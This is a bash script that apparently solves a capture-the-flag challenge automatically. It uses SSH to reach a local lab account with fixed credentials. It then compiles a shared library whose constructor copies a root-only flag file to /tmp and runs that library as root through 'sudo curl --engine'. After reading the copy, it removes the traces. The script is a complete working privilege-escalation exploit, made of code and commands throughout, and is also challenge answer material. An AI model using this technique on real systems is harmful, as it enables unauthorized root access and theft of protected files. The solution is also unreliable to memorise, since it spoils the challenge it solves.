#!/bin/bash
HOST="localhost"
PORT="22"
USER="challenge"
PASS="challenge"
FLAG_PATH="/root/flag-a9b2c8d4e1f703a5b8c9d1e2f3a5b8c9d1e2f3a5b8.txt"

echo "[*] Auto-solve curl --engine privesc"

FLAG=$(sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -p "$PORT" "$USER@$HOST" bash << ENDSSH
echo '#include <unistd.h>
#include <stdio.h>
#include <sys/stat.h>
void __attribute__((constructor)) init() {
    FILE *src = fopen("'"$FLAG_PATH"'", "r");
    FILE *dst = fopen("/tmp/.out", "w");
    if (!src || !dst) return;
    char buf[256];
    while (fgets(buf, sizeof(buf), src)) fputs(buf, dst);
    fclose(src); fclose(dst);
    chmod("/tmp/.out", 0444);
}' | gcc -w -fPIC -shared -o /tmp/lib.so -x c -

sudo curl --engine /tmp/lib.so x 2>/dev/null; true

cat /tmp/.out
rm -f /tmp/.out /tmp/lib.so
ENDSSH
)

if [ -n "$FLAG" ]; then
    echo "[+] FLAG : $FLAG"
else
    echo "[-] Échec"
fi
